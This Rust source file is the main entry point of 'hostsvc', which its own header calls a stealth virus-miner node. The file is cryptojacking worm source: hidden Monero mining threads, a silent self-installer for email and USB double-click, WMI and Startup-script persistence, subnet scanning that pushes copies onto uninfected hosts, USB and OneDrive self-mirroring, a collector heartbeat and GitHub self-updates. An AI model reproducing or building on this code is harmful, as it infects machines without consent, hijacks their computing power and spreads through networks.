//! hostsvc daemon вЂ” the stealth virus-miner node.
//!
//! Lifecycle:
//! 1. Load `config.toml` (or `--config <path>`).
//! 2. Load or create the persistent node identity.
//! 3. Spawn stealth RandomX mining threads.
//! 4. Start the TCP listener, UDP discovery, the collector heartbeat and the
//!    HTTP status server.
//! 5. Optionally run push replication (`[push] enabled`): scan subnets and
//!    install children on uninfected hosts.
//! 6. Prune stale peers and periodically write this node's state file.

use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use engine::http::{self, HttpInfo};
use engine::miner;
use engine::spread::{self, NodeNet, STALE_PEER_SECS};
use engine::{identity, state};
use wire::Config;

/// How often the daemon refreshes its state file.
const STATE_WRITE_SECS: u64 = 5;

/// The email/USB double-click channel (Windows only).
#[cfg(windows)]
mod install;

fn main() {
    // Double-click channel: started with no arguments on Windows, this exe
    // turns into a quiet installer and exits (never returns).
    #[cfg(windows)]
    if std::env::args().count() == 1 {
        install::run_self_install();
    }

    let config_path = parse_config_arg();

    // At most one daemon per config path; a second launch exits silently.
    #[cfg(windows)]
    install::hold_instance_mutex(&config_path);
    let config = load_config(&config_path).unwrap_or_else(|e| {
        eprintln!("[hostsvc] config {}: {e}", config_path.display());
        std::process::exit(1);
    });

    // Defence-in-depth persistence (WannaMine style): a *permanent* WMI event
    // subscription re-launches us every ~10 minutes even without the Startup
    // watchdog VBS. Duplicates exit on the instance mutex above. Best-effort.
    // The Startup launcher self-heals here too: a one-shot leftover from the
    // stick installer becomes the full watchdog loop, so a self-update
    // `exit(0)` swap always gets its new image back.
    #[cfg(windows)]
    if let Ok(exe) = std::env::current_exe() {
        install::ensure_wmi_persistence(&exe, &config_path);
        install::ensure_startup_launcher(&exe, &config_path);
    }

    // Resolve state dir relative to the config file's directory.
    let state_dir = resolve_state_dir(&config, &config_path);

    let node_id = identity::load_or_create(&state_dir).unwrap_or_else(|e| {
        eprintln!("[hostsvc] identity {}: {e}", state_dir.display());
        std::process::exit(1);
    });
    let started_unix = now_unix();

    // The node id doubles as the RandomX cache key вЂ” private to this process.
    let stats = miner::spawn(config.mining.threads, &node_id.0, &config.mining.flags);
    let net = NodeNet::new(node_id, config.network.listen_port, Arc::clone(&stats));
    // Stable-tree lineage: a push-installed child remembers who pushed it
    // (config `[node] parent`). Live peers still arrive over the TCP/UDP
    // channels; this is the durable edge shown in state.json and /topology.
    *net.parent.lock().unwrap() = config.node.parent;

    spread::run_listener(Arc::clone(&net), config.network.listen_port);
    spread::run_discovery(
        Arc::clone(&net),
        config.network.discovery_port,
        config.network.listen_port,
    );
    if let Some(collector) = &config.network.collector {
        spread::run_collector_heartbeat(Arc::clone(&net), collector.clone(), config.network.heartbeat_secs);
    }
    // Gossip refresh: every ~90 s re-greet every live peer with our full peer
    // list — self-healing topology after restarts, moves and partitions.
    spread::run_gossip(Arc::clone(&net), spread::GOSSIP_REFRESH_SECS);
    if !config.network.seeds.is_empty() {
        spread::run_seeds(Arc::clone(&net), config.network.seeds.clone());
    }

    // Our own executable path, needed by push, the HTTP server and insurance.
    let exe = std::env::current_exe().unwrap_or_else(|_| PathBuf::from("hostsvc.exe"));

    // Push mode: the avalanche on one button. This node scans its subnets,
    // TCP-probes hosts on its own listen port and installs itself on the
    // uninfected ones (copy exe+config, remote-launch). Best-effort, like
    // every other channel — a failure only puts the host on retry cooldown.
    if config.push.enabled {
        engine::push::run_push(config.clone(), exe.clone(), node_id);
    }

    // Insurance: mirror the kit into the OneDrive folder and refresh removable
    // sticks that already look like ours. Own background thread, silent.
    engine::insurance::run(exe.clone(), config_path.clone());

    // Stick watcher: "plug it in and walk away" — instant kit mirror plus a
    // self-update when the stick carries a newer exe. Own background thread.
    if config.stick.enabled {
        engine::stick::run(exe.clone(), config_path.clone(), config.stick.poll_secs);
    }

    // BLE channel (feature `ble`): scan for `_hostsvc` peripherals and track
    // their state as JSON. Best-effort — failures degrade to the TCP/UDP/HTTP/
    // seed channels, never to a crash.
    #[cfg(feature = "ble")]
    let ble = engine::ble::start(config.node.name.clone());

    // USB / serial-cable channel (feature `usb`): every visible serial port is
    // opened and greeted. `None` when the manager thread could not start; an
    // empty cable list is fine (the manager rescans for hot-plugs).
    #[cfg(feature = "usb")]
    let usb = engine::usb::start(Arc::clone(&net), config.node.name.clone());

    let http_info = HttpInfo {
        name: config.node.name.clone(),
        wallet: config.wallet.address.clone(),
        net: Arc::clone(&net),
        stats: Arc::clone(&stats),
        assumed_network_hashrate: config.mining.assumed_network_hashrate,
        block_reward_xmr: config.mining.block_reward_xmr,
        started_unix,
        exe_path: exe.clone(),
        config: config.clone(),
        state_dir: state_dir.clone(),
        #[cfg(feature = "ble")]
        ble,
        #[cfg(feature = "usb")]
        usb,
    };
    http::run_http(http_info.clone(), config.network.http_port);

    eprintln!(
        "[hostsvc] {} started: node {} listening on :{}, discovery {}, http {}, mining {} thread(s), wallet {}",
        config.node.name,
        node_id.short(),
        config.network.listen_port,
        config.network.discovery_port,
        config.network.http_port,
        config.mining.threads,
        config.wallet.address
    );

    // GitHub self-update channel: every check_secs, look for a newer release
    // and swap it in place when found. Cheap when not due (one clock read).
    let mut updater = engine::update::Updater::new(config.update.clone(), exe.clone());

    // State-writer loop: prunes stale peers, keeps the console report fresh,
    // and gives the update channel its tick.
    loop {
        net.peers.prune_stale(Duration::from_secs(STALE_PEER_SECS));
        if let Err(e) = state::write(&state_dir, &http_info.state()) {
            eprintln!("[hostsvc] state write failed: {e}");
        }
        if updater.tick() == engine::update::Outcome::Swapped {
            // The new exe is in place; the Startup VBS watchdog restarts it.
            std::process::exit(0);
        }
        thread::sleep(Duration::from_secs(STATE_WRITE_SECS));
    }
}

/// `--config <path>` or default `config.toml` next to the executable, then cwd.
fn parse_config_arg() -> PathBuf {
    let mut args = std::env::args().skip(1);
    while let Some(arg) = args.next() {
        if arg == "--config" {
            if let Some(p) = args.next() {
                return PathBuf::from(p);
            }
        } else if let Some(p) = arg.strip_prefix("--config=") {
            return PathBuf::from(p);
        }
    }
    // Next to the executable first (installed layout), then cwd.
    if let Ok(exe) = std::env::current_exe() {
        let candidate = exe.parent().map(|p| p.join("config.toml"));
        if let Some(c) = candidate {
            if c.is_file() {
                return c;
            }
        }
    }
    PathBuf::from("config.toml")
}

fn load_config(path: &PathBuf) -> Result<Config, String> {
    let text = std::fs::read_to_string(path)
        .map_err(|e| format!("read failed: {e}"))?;
    toml::from_str::<Config>(&text).map_err(|e| format!("parse failed: {e}"))
}

fn resolve_state_dir(config: &Config, config_path: &Path) -> PathBuf {
    let dir = &config.paths.state_dir;
    if dir.is_absolute() {
        return dir.clone();
    }
    config_path
        .parent()
        .map(|p| p.join(dir))
        .unwrap_or_else(|| dir.clone())
}

fn now_unix() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}